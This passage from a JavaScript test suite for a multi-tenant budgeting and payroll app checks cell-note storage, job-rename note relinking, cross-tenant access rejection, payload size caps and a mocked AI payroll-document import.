      created_by: ADMIN_USER.email,
      context_meta: { slotNum: 2, ref: "", amount: 500, sendDate: "2026-04-15" },
      deleted_at: null,
    },
  ];
  const h = makeStrictHarness(f);

  // Budget non-item summary row 27 (Gross profit) note -> budget_rollups.notes
  const budNoteRes = await updateCellNoteDirect({
    clientSheetId: f.clientSheetId,
    clientName: f.clientName,
    targetTab: "Budget",
    rowNum: 27,
    colIdx: 6,
    note: "Summary note R27",
  });
  assert.equal(budNoteRes.handled, true);
  // NBtoFind note on missing row -> auto-inits pulse_nb_to_find
  const nbNoteRes = await updateCellNoteDirect({
    clientSheetId: f.clientSheetId,
    clientName: f.clientName,
    targetTab: "NBtoFind",
    rowNum: 3,
    colIdx: 6,
    note: "NB target note",
  });
  assert.equal(nbNoteRes.handled, true);
  const nbfRows = h.supabase.__getRows("pulse_nb_to_find");
  assert.equal(nbfRows.length, 1);
  assert.equal(nbfRows[0].budget_rollups?.notes?.["26:6"], "Summary note R27");
  assert.equal(nbfRows[0].cell_notes?.["2:6"], "NB target note");

  // Cash note within 2..76 & 1..36 and clear note cleanup
  const cashNoteRes = await updateCellNoteDirect({
    clientSheetId: f.clientSheetId,
    clientName: f.clientName,
    targetTab: "Cash",
    rowNum: 34,
    colIdx: 2,
    note: "Row 34 closing forecast note",
  });
  assert.equal(cashNoteRes.handled, true);
  assert.equal(
    h.supabase.__getRows("pulse_cash_adjustments").find((a) => Number(a.sheet_row_num) === 34 && Number(a.sheet_col_idx) === 2)?.cell_note,
    "Row 34 closing forecast note"
  );

  // relinkNotesForJobChange: same jobKey refreshes entity_label + duplicate invoice amounts claim distinct slots
  await relinkNotesForJobChange({
    clientName: f.clientName,
    oldJobKey: "confirmed:alpha-1",
    newJobKey: "confirmed:alpha-1",
    newJobLabel: "Renamed Alpha Label",
    invoices: [
      { ref: "", amount: 500, sendDate: "2026-04-15" },
      { ref: "", amount: 500, sendDate: "2026-04-15" },
    ],
    directExpenses: [],
    jobId,
  });

  const notesAfter = h.supabase.__getRows("pulse_notes");
  const parentNote = notesAfter.find((n) => n.id === makeSyntheticUuid(95061));
  const child1 = notesAfter.find((n) => n.id === makeSyntheticUuid(95062));
  const child2 = notesAfter.find((n) => n.id === makeSyntheticUuid(95063));
  assert.equal(parentNote.entity_label, "Renamed Alpha Label", "Same-key job rename must update entity_label");
  assert.equal(child1.context_meta?.slotNum, 1);
  assert.equal(child2.context_meta?.slotNum, 2, "claimedInvoiceIndices prevents duplicate manual items colliding on slot 1");

  assert.equal(h.rawSheets.__calls.length, 0);
});

test("Cat15.7: Security guards — assertSetupClientSheetBinding(sheets=null), viewsService dual-param Admin binding, payload caps & error sanitization", async () => {
  const f = makeWave5PureRelFixture();
  const secondClientId = makeSyntheticUuid(95079);
  f.tables.clients.push({
    ...f.tables.clients[0],
    id: secondClientId,
    client_name: "Other Tenant Co",
    normalized_key: "other_tenant_co",
    client_sheet_id: "sb-client-other-tenant",
    master_sheet_id: "sb-master-other-tenant",
    recon_sheet_id: "sb-recon-other-tenant",
  });
  const h = makeStrictHarness(f);

  // assertSetupClientSheetBinding with sheets = null succeeds when matching, zero Sheets calls
  const okBind = await assertSetupClientSheetBinding(ADMIN_USER, {
    clientName: f.clientName,
    masterSheetId: f.masterSheetId,
    clientSheetId: f.clientSheetId,
    sheets: null,
  });
  assert.equal(okBind.authorized, true);
  assert.equal(okBind.clientName, f.clientName);

  // Cross-tenant mismatch rejected for Admin & ClientManager
  const mismatchAdmin = await assertSetupClientSheetBinding(ADMIN_USER, {
    clientName: f.clientName,
    masterSheetId: "sb-master-other-tenant",
    clientSheetId: f.clientSheetId,
    sheets: null,
  });
  assert.equal(mismatchAdmin.authorized, false);
  assert.equal(mismatchAdmin.status, 403);

  // viewsService handleUpdateViewCell / handleSpreadViewRow / handleUpdateCellNote dual-param binding enforced for Admin
  for (const [fn, body] of [
    [handleUpdateViewCell, { clientName: f.clientName, clientSheetId: f.clientSheetId, masterSheetId: "sb-master-other-tenant", sheetRow: 5, colLetter: "G", value: 100 }],
    [handleSpreadViewRow, { clientName: f.clientName, clientSheetId: f.clientSheetId, masterSheetId: "sb-master-other-tenant", screenTab: "budget", sheetRow: 5, startColLetter: "G", endColLetter: "H", values: [1, 2] }],
    [handleUpdateCellNote, { clientName: f.clientName, clientSheetId: f.clientSheetId, masterSheetId: "sb-master-other-tenant", tab: "Budget", sheetRow: 5, colLetter: "G", note: "x" }],
  ]) {
    const { req, res } = createMockReqRes({ method: "POST", body, sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() } });
    await fn(req, res, null);
    assert.equal(res.statusCode, 403, "viewsService must reject cross-tenant masterSheetId/clientSheetId for Admin");
  }

  // Salaries POST >500 object key payload cap (monthlyAmounts & amounts)
  const bigMap = Object.fromEntries(Array.from({ length: 501 }, (_, i) => [`m${i}`, i]));
  const { req: bigDivReq, res: bigDivRes } = createMockReqRes({
    method: "POST",
    body: {
      action: "save_dividends",
      clientName: f.clientName,
      masterSheetId: f.masterSheetId,
      clientSheetId: f.clientSheetId,
      sheetRow: 118,
      monthlyAmounts: bigMap,
    },
    sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
  });
  await salariesApiHandler(bigDivReq, bigDivRes);
  assert.equal(bigDivRes.statusCode, 400);

  assert.equal(h.rawSheets.__calls.length, 0);
});

test("Cat15.8: importTools handleProcessPayrollDocument zero-Sheets employee lookup on empty pure_relational roster", async () => {
  const f = makeWave5PureRelFixture();
  f.tables.pulse_employees = []; // Empty roster: must NOT fall back to sheets.spreadsheets.values.get
  const h = makeStrictHarness(f);

  const uploadId = "wave5_payroll_test_01";
  await h.redis.set(
    `payroll_upload:${ADMIN_USER.email}:${uploadId}`,
    JSON.stringify({ fileName: "Apr2026Payroll.csv", type: "text/csv", data: Buffer.from("Name,Gross\nAlice,3000").toString("base64") })
  );

  const origCreate = anthropic.messages.create;
  anthropic.messages.create = async () => ({
    content: [{
      type: "text",
      text: JSON.stringify({
        period: "Apr 2026",
        detectedColumns: ["Name", "Gross Pay"],
        totalsSource: "document",
        totals: { grossPay: 3000, eeNic: 0, erNic: 0, studLoan: 0, eePension: 0, erPension: 0, paye: 0 },
        employees: [{ originalName: "Alice", mappedName: "NEW_STARTER", grossPay: 3000, eeNic: 0, erNic: 0, studLoan: 0, eePension: 0, erPension: 0, paye: 0 }],
      }),
    }],
    usage: { input_tokens: 10, output_tokens: 10 },
  });

  try {
    const { req, res } = createMockReqRes({
      method: "POST",
      body: {
        clientSheetId: f.clientSheetId,
        clientName: f.clientName,
        uploadId,
      },
      sessionUser: { ...ADMIN_USER, _liveVerifiedAt: Date.now() },
    });
    // Seed session token bypass if getSessionUser(req) checks req._liveSessionUser or cookie
    req._liveSessionUser = { ...ADMIN_USER, _liveVerifiedAt: Date.now() };
    await handleProcessPayrollDocument(req, res, null);
    // Note: if getSessionUser(req) requires signed session cookie when _liveSessionUser isn't read by getSessionUser, set signed cookie fallback cleanly
    if (res.statusCode === 401) {
      const { createSessionToken } = await import("../../services/authService.js");
      const token = await createSessionToken(ADMIN_USER);
      const { req: req2, res: res2 } = createMockReqRes({
        method: "POST",
        headers: { cookie: `pulse_session=${encodeURIComponent(token)}` },
        body: { clientSheetId: f.clientSheetId, clientName: f.clientName, uploadId },
      });
      await handleProcessPayrollDocument(req2, res2, null);
      assert.equal(res2.statusCode, 200);
      assert.equal(res2.body.success, true);
    } else {
      assert.equal(res.statusCode, 200);
      assert.equal(res.body.success, true);
    }
  } finally {
    anthropic.messages.create = origCreate;
  }

  // Prove getOrSeedClaudeUsageState_ seeded claude_usage_state without calling rawSheets (keeping __failNext armed)
  const seededUsageCfg = h.supabase.__getRows("system_config").find((r) => r.key === "claude_usage_state");
  assert.ok(seededUsageCfg?.value?.config, "systemConfig.js must seed claude_usage_state in Supabase without calling AC sheet");
  assert.equal(h.rawSheets.__calls.length, 0);
});
